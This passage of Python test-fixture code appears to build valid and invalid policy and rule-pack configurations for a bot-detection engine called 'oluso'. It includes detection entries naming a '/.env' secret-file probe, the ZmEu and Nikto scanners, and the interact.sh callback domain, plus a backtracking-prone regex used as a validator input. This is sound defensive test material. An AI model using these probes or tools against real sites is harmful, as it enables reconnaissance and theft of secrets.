        policy(actions={"a": {"challenge_at": 90, "block_at": 50}}), policy(actions={"a": {"min_trust": 9}}),
        policy(actions={"a": {"below_trust": "allow"}}), policy(actions={"a": {"weights": {"ua_tool": -1}}}),
        policy(actions={"a": {"weights": {"ua_tool": "5"}}}), policy(actions={"a": {"disabled": "ua_tool"}}),
        policy(actions={"a": {"key_values": {"card": ["a"]}}}), policy(outcomes={"a": "ban"}),
        policy(outcomes={"failure": "failure"}),
        policy(keys={"ip": {}}), policy(keys={"Card Number": {}}), policy(keys={"a": {"prefix_of": "b", "digits": 3}}),
        policy(keys={"a": {}, "b": {"prefix_of": "a", "digits": 3}}),
        policy(keys={"a": {"normalize": "digits"}, "b": {"prefix_of": "a"}}),
        policy(failure_statuses=[99]), policy(failure_statuses=[]), policy(network_prefixes={"ipv4": 33}),
        policy(network_prefixes={"ipv4": 24, "ipv6": 48}), policy(caught_elsewhere={"verdict": "allow"}),
        policy(caught_elsewhere={}),
        policy(known_paths=[{"paths": ["x"]}]), policy(known_paths=[]), policy(known_paths=[{"paths": ["/a/*/b"]}]),
        policy(known_paths=[{"paths": ["/*"]}]), policy(known_paths=[{"paths": ["/a/{b}", "/c/*"]}]),
        policy(known_paths=[{"paths": ["/"], "hosts": ["other.example.com"]}]),
        policy(actions={"a": {"limits": [limit("a", "all", 1, surge_factor=2)]}}),
        policy(global_limits=[limit("a", "session", 1)]), policy(keys={"card": {}},
            global_limits=[limit("a", "card", 1)]),
        policy(keys={"card": {}}, actions={"a": {"key_values": {"card": ["a"]}}}), policy(challenge={"difficulty": 7}),
        policy(challenge={"difficulty": 29}), policy(challenge={"max_uses": 0}),
        policy(challenge={"provider": provider}),
        policy(challenge={"provider": {**provider, "name": "nobody"}}),
        policy(challenge={"provider": {**provider, "hosts": []}}),
        policy(challenge={"provider": {**provider, "secret": "x"}}),
        policy(challenge={"provider": {**provider, "size": "huge"}}),
        policy(challenge={"provider": {**provider, "min_score": 0.5}}),
        policy(challenge={"provider": {**provider, "timeout": 11}}),
        policy(session_keys="sid"), policy(session_keys=["sid"]), policy(session_keys=["wp_in_*"]),
        policy(session_keys=["*"]), policy(session_keys=["wp_*_in"]), policy(session_keys=["a**"])]
    path = {"field": "path", "op": "prefix", "value": "/a"}
    whens = [path, {}, {"all": []}, {"all": [path], "any": [path]}, {"not": [path]}, {"field": "nothing",
        "op": "exists"},
             {"field": "query:", "op": "exists"}, {"field": "path", "op": "is", "value": "/a"}, {"field": "path",
             "op": "equals", "value": "a"},
             {"field": "path", "op": "exists", "value": 1}, {"field": "path", "op": "gt", "value": 1},
             {"field": "asn", "op": "gt", "value": 1},
             {"field": "asn", "op": "equals", "value": "1"}, {"field": "ip", "op": "equals", "value": "192.0.2.0/24"},
             {"field": "ip", "op": "in_network", "value": ["junk"]}, {"field": "ip", "op": "in_network",
             "value": ["192.0.2.0/24"]},
             {"field": "query:a", "op": "in", "value": []}, {"field": "query:a", "op": "gt", "value": "5"},
             {"field": "query:a", "op": "gt", "value": True},
             {"field": "query:a", "op": "longer_than", "value": -1}, {"field": "query:a", "op": "equals", "value": " "},
             {"field": "query:a", "op": "matches", "value": "(a+)+$"}, {"field": "query:a", "op": "matches",
             "value": "(?=a)b"},
             {"field": "query:a", "op": "matches", "value": "("}, {"field": "query:a", "op": "matches",
             "value": "^[a-z]{1,20}$"},
             {"field": "query:a", "op": "matches", "value": ".*a.*b.*c"}, {"field": "query:a", "op": "matches",
             "value": r"(a)\1"},
             {"field": "query:a", "op": "equals", "value": "b", "ignore_case": "yes"}, {"field": "path",
             "op": "equals", "value": "/a", "ignore_case": True},
             {"not": {"not": {"not": {"not": {"not": {"not": {"not": {"not": {"not": path}}}}}}}}}]
    extends = {"name": "a", "version": "1", "extends": "oluso:community"}
    packs = [pack(rule("test/a", when, {"path": "/a"})) for when in whens] + [
        {}, {"name": "a"}, {"name": "a", "version": "1"}, {"name": "a", "version": "1", "typo": 1},
        pack(extends="oluso:nothing"),
        pack(extends="oluso:default"), pack(extends="other.json"), pack(rule("Bad Id", path)), pack(rule("a/b", path),
            rule("a/b", path)),
        pack(rule("a/b", path, weight=-1)), pack(rule("a/b", path, weight=101)), pack(rule("a/b", path, mode="off")),
        pack({k: v for k, v in rule("a/b", path).items() if k != "examples"}), pack(rule("a/b", path, version=0)),
        pack(rule("ua_tool", path)), pack(blocked_networks=[{"cidr": "junk"}]),
        pack(blocked_networks=[{"cidr": "192.0.2.0/24", "expires": "soon"}]),
        pack(blocked_networks=[{"cidr": "192.0.2.7/24"}]), pack(scanner_paths="x"),
        pack(min_browser_versions={"chrome": "5"}),
        pack(datacenter_asns={"AS1": "a"}), pack(verified_crawlers=[{"name": "a"}]),
        *[pack(extends="oluso:default", remove=remove) for remove in (
            {}, {"scanner_paths": ["/.ENV "]}, {"scanner_paths": ["/not-listed"]}, {"bad_user_agents": ["ZmEu"]},
            {"bad_user_agents": ["zmeu"]}, {"tool_headers": ["Trace-Test: Nikto"], "oob_domains": ["interact.sh"]},
            None, ["/.env"], {"scanner_path": ["/.env"]}, {"rules": ["a/b"]}, {"scanner_paths": "/.env"},
            {"scanner_paths": [1]})],
        pack(remove={"scanner_paths": ["/.env"]}), pack(scanner_user_agent_markers=["example-scan"]),
        pack(scanner_user_agent_markers=[1]), pack(tool_headers=["x-example", "trace-test: example"]),
        pack(tool_headers=["two words"]), pack(tool_headers=[": value"]), pack(tool_headers={"x-example": ""}),
        {**extends, "overrides": {"oluso/nothing": {"weight": 1}}}, {**extends,
        "overrides": {"oluso/debugger-session": {"weight": 500}}},
        {**extends, "overrides": {"oluso/debugger-session": {"weight": 5}}}]
    return [{"kind": kind, "data": data} for kind, items in (("policy", policies), ("rulepack",
        packs)) for data in items]


def groups() -> Dict[str, List[dict]]:
    made = {"signals": signals, "routes": routes, "rules": rules, "limits": limits, "flags": flags, "keys": keys,
            "swap": swaps, "challenges": challenges, "python-tokens": python_tokens, "providers": provider_scenes,
            "runtime": runtime}
    return {name: [scene.data() for scene in build()] for name, build in made.items()}
